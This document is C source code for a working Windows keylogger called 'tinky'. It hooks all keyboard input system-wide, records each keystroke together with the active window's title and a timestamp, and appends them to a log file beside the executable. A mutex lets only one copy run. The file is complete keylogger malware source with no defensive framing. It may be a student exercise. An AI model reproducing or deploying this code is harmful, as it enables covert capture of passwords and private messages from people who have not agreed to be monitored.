#include "tinky.h"

HHOOK g_keyboard_hook = NULL;
HWND g_last_foreground_window = NULL;
char g_log_path[MAX_PATH] = {0};

static void log_keystroke(const char *text)
{
        FILE *file;
        errno_t err;

        err = fopen_s(&file, g_log_path, "a");
        if (err || !file)
                return;

        fprintf(file, "%s", text);
        fclose(file);
}

static void log_foreground_window(void)
{
        HWND hwnd;
        char title[MAX_LOG_TITLE];
        char time_str[MAX_LOG_TIME];
        time_t raw_time;
        struct tm time_info;
        char log_entry[MAX_LOG_TITLE + MAX_LOG_TIME + 32];

        hwnd = GetForegroundWindow();
        if (hwnd == g_last_foreground_window)
                return;

        g_last_foreground_window = hwnd;
        if (!GetWindowTextA(hwnd, title, sizeof(title)))
                title[0] = '\0';

        time(&raw_time);
        if (localtime_s(&time_info, &raw_time))
                return;

        if (!strftime(time_str, sizeof(time_str), "%d.%m.%Y %H:%M:%S", &time_info))
                return;

        snprintf(log_entry, sizeof(log_entry), "\n[%s] - '%s'\n", time_str, title);
        log_keystroke(log_entry);
}

static BOOL keystroke_to_unicode(KBDLLHOOKSTRUCT *keyboard, char *buffer, size_t size)
{
        BYTE keys[256];
        HKL layout;
        wchar_t chars[MAX_LOG_CHARS] = {0};
        int result;

        if (!GetKeyboardState(keys))
                return FALSE;

        layout = GetKeyboardLayout(GetWindowThreadProcessId(GetForegroundWindow(), NULL));
        result = ToUnicodeEx(keyboard->vkCode, keyboard->scanCode, keys,
                        chars, MAX_LOG_CHARS - 1, 0, layout);

        if (result <= 0)
                return FALSE;

        chars[result] = L'\0';
        if (WideCharToMultiByte(CP_UTF8, 0, chars, -1, buffer, (int)size, NULL, NULL) <= 0)
                return FALSE;

        return TRUE;
}

LRESULT CALLBACK keyboard_hook_proc(int code, WPARAM wparam, LPARAM lparam)
{
        KBDLLHOOKSTRUCT *keyboard;
        char char_buffer[MAX_LOG_CHARS];

        if (code != HC_ACTION || (wparam != WM_KEYDOWN && wparam != WM_SYSKEYDOWN))
                return CallNextHookEx(g_keyboard_hook, code, wparam, lparam);

        log_foreground_window();

        keyboard = (KBDLLHOOKSTRUCT *)lparam;

        switch (keyboard->vkCode) {
                case VK_SHIFT:
                case VK_LSHIFT:
                case VK_RSHIFT:
                        log_keystroke("Shift");
                        break;
                case VK_CONTROL:
                case VK_LCONTROL:
                case VK_RCONTROL:
                        log_keystroke("Ctrl");
                        break;
                case VK_MENU:
                case VK_LMENU:
                case VK_RMENU:
                        log_keystroke("Alt");
                        break;
                case VK_RETURN:
                        log_keystroke("\\n\n");
                        break;
                case VK_TAB:
                        log_keystroke("[TAB]");
                        break;
                case VK_BACK:
                        log_keystroke("[BACKSPACE]");
                        break;
                default:
                        if (keystroke_to_unicode(keyboard, char_buffer, sizeof(char_buffer)))
                                log_keystroke(char_buffer);
                        break;
        }

        return CallNextHookEx(g_keyboard_hook, code, wparam, lparam);
}

static BOOL create_mutex(void)
{
        HANDLE mutex;

        mutex = CreateMutexA(NULL, TRUE, "tinky_mutex");
        if (!mutex)
                return FALSE;

        if (GetLastError() == ERROR_ALREADY_EXISTS) {
                CloseHandle(mutex);
                return FALSE;
        }

        return TRUE;
}

static void init_log_path(void)
{
        char *separator;

        if (GetModuleFileNameA(NULL, g_log_path, MAX_PATH)) {
                separator = strrchr(g_log_path, '\\');
                if (separator) {
                        *(separator + 1) = '\0';
                        strcat_s(g_log_path, MAX_PATH, WINKEY_LOG);
                        return;
                }
        }
        strcpy_s(g_log_path, MAX_PATH, WINKEY_LOG);
}

int main(void)
{
        MSG msg;

        if (!create_mutex())
                return 1;

        init_log_path();

        g_keyboard_hook = SetWindowsHookExA(WH_KEYBOARD_LL, keyboard_hook_proc,
                        GetModuleHandleA(NULL), 0);
        if (!g_keyboard_hook)
                return 1;

        while (GetMessageA(&msg, NULL, 0, 0)) {
                TranslateMessage(&msg);
                DispatchMessageA(&msg);
        }

        UnhookWindowsHookEx(g_keyboard_hook);
        return 0;
}
